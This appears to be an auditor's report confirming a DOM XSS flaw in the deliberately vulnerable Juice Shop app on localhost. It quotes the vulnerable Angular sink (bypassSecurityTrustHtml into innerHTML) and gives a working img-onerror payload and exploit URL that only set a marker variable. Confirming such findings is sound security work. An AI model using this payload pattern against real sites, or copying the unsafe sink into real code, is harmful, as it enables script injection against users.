# H3 audit — independent reproduction

**Hypothesis:** Search query parameter is bound with `bypassSecurityTrustHtml` into `innerHTML`, enabling DOM XSS via the search box.  
**Class:** `localXssChallenge`  
**Location:** `GET /#/search?q=` (frontend `search-result.component.ts` / `searchValue`)  
**Auditor method:** Independent source read + headless Playwright DOM execution (verifier evidence not read)  
**Marker (auditor-owned):** `AUDIT_H3_DOMXSS_9f3a`

## Source observation (independent)

`targets/juice-shop/frontend/src/app/search-result/search-result.component.ts` — `filterTable()`:

```typescript
let queryParam: string = this.route.snapshot.queryParams.q
if (queryParam) {
  queryParam = queryParam.trim()
  // ...
  this.dataSource.filter = queryParam.toLowerCase()
  this.searchValue = this.sanitizer.bypassSecurityTrustHtml(queryParam)
}
```

Template `search-result.component.html`:

```html
@if (searchValue) {
  ...
  <span id="searchValue" [innerHTML]="searchValue"></span>
```

The raw `q` query string is marked trusted and bound into Angular `[innerHTML]`, so attacker-controlled HTML is parsed into the DOM without sanitization.

## Live reproduction against http://localhost:3000

Tooling: Playwright Chromium (headless), auditor-designed payload (not taken from verifier notes).

### Control — benign query

```
GET /#/search?q=apple
```

- `#searchValue` `innerHTML`: `apple` (text only)
- `window.__AUDIT_H3`: `undefined`
- No script execution

### Exploit — auditor payload via URL

Payload designed for an `innerHTML` sink (event-handler path; classic `<script>` often does not run when inserted via `innerHTML`):

```html
<img src=x id=auditH3img onerror="window.__AUDIT_H3='AUDIT_H3_DOMXSS_9f3a'">
```

URL:

```
http://localhost:3000/#/search?q=%3Cimg%20src%3Dx%20id%3DauditH3img%20onerror%3D%22window.__AUDIT_H3%3D'AUDIT_H3_DOMXSS_9f3a'%22%3E
```

**Observed DOM** (`#searchValue` outerHTML):

```html
<span id="searchValue"><img src="x" id="auditH3img" onerror="window.__AUDIT_H3='AUDIT_H3_DOMXSS_9f3a'"></span>
```

**Observed JS side-effect:**

| Check | Result |
|-------|--------|
| `#auditH3img` present | yes |
| `window.__AUDIT_H3` | `AUDIT_H3_DOMXSS_9f3a` |

The broken-image `onerror` handler ran in page context — confirmed DOM XSS.

### Exploit — same class via search UI

Typed into the mat search box and submitted with Enter:

```html
<img src=x onerror="window.__AUDIT_H3_UI='UI_AUDIT_H3_DOMXSS_9f3a'">
```

- Navigated to `/#/search?q=...` with the payload
- `#searchValue` `innerHTML` contained the injected `<img ... onerror=...>`
- `window.__AUDIT_H3_UI` = `UI_AUDIT_H3_DOMXSS_9f3a`

## Verdict

**audited-confirmed.** Independent source review matches the sink claim (`bypassSecurityTrustHtml` → `[innerHTML]` on `q`), and a unique auditor marker executed in the live browser both via crafted URL and via the search box UI.
